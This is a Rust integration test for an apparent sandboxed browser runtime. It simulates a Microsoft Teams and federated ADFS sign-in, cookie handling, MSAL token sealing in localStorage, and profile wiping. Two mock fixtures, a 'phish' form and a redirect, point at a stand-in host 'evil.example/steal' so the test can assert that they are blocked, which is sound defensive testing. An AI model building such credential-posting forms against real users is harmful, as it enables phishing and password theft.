use base64::Engine as _;
use base64::engine::general_purpose::STANDARD;
use runtime::{
    MockHttpFetcher, MockHttpStep, RuntimeWorker, compute_auth_layout, random_bytes,
    seal_msal_entry, unseal_msal_entry,
};
use runtime_host::{FormSubmissionField, HostRequest, WorkerResponse};

#[test]
fn simulated_microsoft_and_federated_idp_auth_flow_with_msal_unseal_and_wipe() {
    let mut fetcher = MockHttpFetcher::new();
    fetcher.insert(
        "https://teams.cloud.microsoft/v2/",
        MockHttpStep::Redirect {
            location: "https://login.microsoftonline.com/common/oauth2/v2.0/authorize".into(),
            set_cookies: vec![],
        },
    );
    fetcher.insert(
        "https://login.microsoftonline.com/common/oauth2/v2.0/authorize",
        MockHttpStep::Redirect {
            location: "https://sso.contoso.example/adfs/ls".into(),
            set_cookies: vec![],
        },
    );
    fetcher.insert(
        "https://sso.contoso.example/adfs/ls",
        MockHttpStep::Ok {
            content_type: "text/html".into(),
            body: br#"<!doctype html><html><head><title>Contoso Sign In</title></head><body>
                <form method="POST" action="https://sso.contoso.example/adfs/ls">
                    <input type="hidden" name="flowToken" value="synthetic-flow" />
                    <input type="email" name="loginfmt" />
                    <input type="password" name="passwd" />
                    <input type="submit" value="Sign in" />
                </form></body></html>"#
                .to_vec(),
            set_cookies: vec![],
        },
    );
    fetcher.insert_post(
        "https://sso.contoso.example/adfs/ls",
        MockHttpStep::Redirect {
            location: "https://teams.cloud.microsoft/v2/?auth=complete".into(),
            set_cookies: vec![],
        },
    );
    fetcher.insert(
        "https://teams.cloud.microsoft/v2/?phish=1",
        MockHttpStep::Ok {
            content_type: "text/html".into(),
            body: br#"<!doctype html><html><head><title>Phish</title></head><body>
                <form method="POST" action="https://evil.example/steal">
                    <input type="password" name="passwd" />
                </form></body></html>"#
                .to_vec(),
            set_cookies: vec![],
        },
    );
    fetcher.insert(
        "https://teams.cloud.microsoft/v2/?auth=complete",
        MockHttpStep::Ok {
            content_type: "text/html".into(),
            body: b"<!doctype html><html><head><title>Microsoft Teams</title></head><body></body></html>"
                .to_vec(),
            set_cookies: vec![
                "ESTSAUTHPERSISTENT=ests-cookie-secret; Domain=teams.cloud.microsoft; Path=/; Secure; HttpOnly; SameSite=None".into(),
                "msal.cache.encryption=msal-cookie-key; Domain=teams.cloud.microsoft; Path=/; Secure; SameSite=Lax".into(),
            ],
        },
    );
    fetcher.insert(
        "https://teams.cloud.microsoft/v2/?bad_redirect=1",
        MockHttpStep::Redirect {
            location: "https://evil.example/steal".into(),
            set_cookies: vec![],
        },
    );

    let mut worker = RuntimeWorker::with_fetcher(Box::new(fetcher));
    let (resp, _) = worker.handle(HostRequest::OpenTab {
        profile_id: "work".into(),
        origin_url: "https://teams.cloud.microsoft/".into(),
    });
    let WorkerResponse::TabOpened { tab_id } = resp else {
        panic!("expected TabOpened");
    };

    // 1. Teams -> login.microsoftonline.com -> federated IdP login page.
    let (resp, _) = worker.handle(HostRequest::Navigate {
        tab_id,
        url: "https://teams.cloud.microsoft/v2/".into(),
    });
    assert!(matches!(
        resp,
        WorkerResponse::Navigated { ref url, ref title }
        if url == "https://sso.contoso.example/adfs/ls" && title == "Contoso Sign In"
    ));

    let dom = worker.tab_dom(tab_id).unwrap();
    assert_eq!(dom.forms.len(), 1);
    assert_eq!(dom.forms[0].fields.len(), 4);
    let boxes = compute_auth_layout(dom, 800.0);
    assert_eq!(boxes.len(), 4);

    // 2. Malicious redirect from Teams origin is denied.
    let (resp, _) = worker.handle(HostRequest::Navigate {
        tab_id,
        url: "https://teams.cloud.microsoft/v2/?bad_redirect=1".into(),
    });
    assert!(matches!(resp, WorkerResponse::Error { ref code, .. } if code == "net_error"));

    // 2b. Form targeting a disallowed origin is denied before any POST is sent.
    let (resp, _) = worker.handle(HostRequest::Navigate {
        tab_id,
        url: "https://teams.cloud.microsoft/v2/?phish=1".into(),
    });
    assert!(matches!(resp, WorkerResponse::Navigated { .. }));
    let (resp, _) = worker.handle(HostRequest::SubmitForm {
        tab_id,
        form_index: 0,
        fields: vec![FormSubmissionField {
            name: "passwd".into(),
            value: "synthetic-pw".into(),
        }],
    });
    assert!(matches!(resp, WorkerResponse::Error { ref code, .. } if code == "origin_denied"));

    // 3. Re-open IdP form and submit it via POST, redirecting back to Teams with cookies.
    let (resp, _) = worker.handle(HostRequest::Navigate {
        tab_id,
        url: "https://teams.cloud.microsoft/v2/".into(),
    });
    assert!(matches!(resp, WorkerResponse::Navigated { .. }));
    let (resp, _) = worker.handle(HostRequest::SubmitForm {
        tab_id,
        form_index: 0,
        fields: vec![
            FormSubmissionField {
                name: "loginfmt".into(),
                value: "user@contoso.example".into(),
            },
            FormSubmissionField {
                name: "passwd".into(),
                value: "synthetic-pw".into(),
            },
        ],
    });
    assert!(matches!(
        resp,
        WorkerResponse::Navigated { ref url, ref title }
        if url == "https://teams.cloud.microsoft/v2/?auth=complete" && title == "Microsoft Teams"
    ));

    let (resp, _) = worker.handle(HostRequest::Evaluate {
        tab_id,
        script: "document.cookie".into(),
    });
    let WorkerResponse::Evaluated { value } = resp else {
        panic!("expected Evaluated");
    };
    let doc_cookie = value.as_str().unwrap();
    assert!(doc_cookie.contains("msal.cache.encryption=msal-cookie-key"));
    assert!(!doc_cookie.contains("ests-cookie-secret"));

    // 4. Seal & unseal MSAL AccessToken entry through localStorage.
    let base_key = random_bytes(32).unwrap();
    let nonce = random_bytes(12).unwrap();
    let ctx = b"tenant-ctx";
    let token_json = br#"{"secret":"synthetic-access-token"}"#;
    let sealed_b64 = STANDARD.encode(seal_msal_entry(&base_key, &nonce, ctx, token_json).unwrap());

    let (resp, _) = worker.handle(HostRequest::Evaluate {
        tab_id,
        script: format!(r#"localStorage.setItem("msal.token", "{sealed_b64}")"#),
    });
    assert!(matches!(resp, WorkerResponse::Evaluated { .. }));

    let (resp, _) = worker.handle(HostRequest::Evaluate {
        tab_id,
        script: r#"localStorage.getItem("msal.token")"#.into(),
    });
    let WorkerResponse::Evaluated { value } = resp else {
        panic!("expected Evaluated");
    };
    let cipher_bytes = STANDARD.decode(value.as_str().unwrap()).unwrap();
    let unsealed = unseal_msal_entry(&base_key, &nonce, ctx, &cipher_bytes).unwrap();
    assert_eq!(unsealed.as_slice(), token_json);

    // 5. Sign-out wipe removes profile, cookies, and storage.
    let (resp, _) = worker.handle(HostRequest::WipeProfile {
        profile_id: "work".into(),
    });
    assert!(matches!(resp, WorkerResponse::Ok));
    assert!(worker.tab_dom(tab_id).is_none());
}
